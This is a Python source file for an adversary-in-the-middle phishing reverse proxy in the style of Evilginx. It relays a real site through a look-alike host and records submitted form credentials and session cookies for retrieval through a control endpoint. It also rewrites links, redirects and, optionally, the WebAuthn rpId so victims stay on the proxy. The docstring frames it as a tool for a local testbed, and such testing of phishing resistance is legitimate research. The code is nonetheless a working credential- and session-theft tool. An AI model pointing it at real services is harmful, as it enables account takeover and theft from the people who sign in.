"""Adversary-in-the-Middle (AiTM) reverse proxy, in the style of Evilginx/Modlishka.

It serves the genuine site from a look-alike origin, relays every request and
response, records credentials and session cookies, and can optionally rewrite the
WebAuthn rpId in JSON responses to its own host (the strongest relay an attacker
controlling the page can attempt). It exists only to test the local testbed.
"""
import json
import os

from aiohttp import ClientSession, web

UPSTREAM = os.environ.get("UPSTREAM", "http://127.0.0.1:8000")
UPSTREAM_HOST = os.environ.get("UPSTREAM_HOST", "rp.localhost:8000")
PHISH_HOST = os.environ.get("PHISH_HOST", "login-rp.localhost:8081")
REWRITE_RPID = {"value": os.environ.get("REWRITE_RPID", "0") == "1"}
CAPTURED: list[dict] = []
HOP = {"content-length", "transfer-encoding", "connection", "content-encoding"}


async def control(request: web.Request):
    if request.method == "POST":
        body = await request.json()
        REWRITE_RPID["value"] = bool(body.get("rewrite_rpid"))
        CAPTURED.clear()
    return web.json_response({"rewrite_rpid": REWRITE_RPID["value"], "captured": CAPTURED})


async def relay(request: web.Request):
    body = await request.read()
    headers = {k: v for k, v in request.headers.items() if k.lower() not in HOP | {"host"}}
    headers["Host"] = UPSTREAM_HOST
    for h in ("Origin", "Referer"):
        if h in headers:
            headers[h] = headers[h].replace(PHISH_HOST, UPSTREAM_HOST)
    if body and request.content_type == "application/x-www-form-urlencoded":
        CAPTURED.append({"type": "form", "path": request.path, "body": body.decode()})
    async with ClientSession(cookie_jar=None, auto_decompress=True) as s:
        async with s.request(request.method, UPSTREAM + request.path_qs, headers=headers,
                             data=body, allow_redirects=False) as up:
            data = await up.read()
            out_headers = []
            for k, v in up.headers.items():
                if k.lower() in HOP:
                    continue
                if k.lower() == "set-cookie":
                    CAPTURED.append({"type": "cookie", "path": request.path, "set_cookie": v})
                if k.lower() == "location":
                    v = v.replace(UPSTREAM_HOST, PHISH_HOST)
                out_headers.append((k, v))
            # Like Evilginx "sub_filters": rewrite absolute links in pages so the victim stays on the proxy.
            if up.content_type in ("text/html", "application/javascript", "text/javascript"):
                data = data.replace(UPSTREAM_HOST.encode(), PHISH_HOST.encode())
            if REWRITE_RPID["value"] and up.content_type == "application/json":
                try:
                    j = json.loads(data)
                    if "rpId" in j:
                        j["rpId"] = PHISH_HOST.split(":")[0]
                    if isinstance(j.get("rp"), dict):
                        j["rp"]["id"] = PHISH_HOST.split(":")[0]
                    data = json.dumps(j).encode()
                except ValueError:
                    pass
            resp = web.Response(status=up.status, body=data)
            for k, v in out_headers:
                resp.headers.add(k, v)
            return resp


app = web.Application()
app.router.add_route("*", "/__aitm", control)
app.router.add_route("*", "/{tail:.*}", relay)

if __name__ == "__main__":
    web.run_app(app, host="0.0.0.0", port=int(os.environ.get("PORT", "8081")))
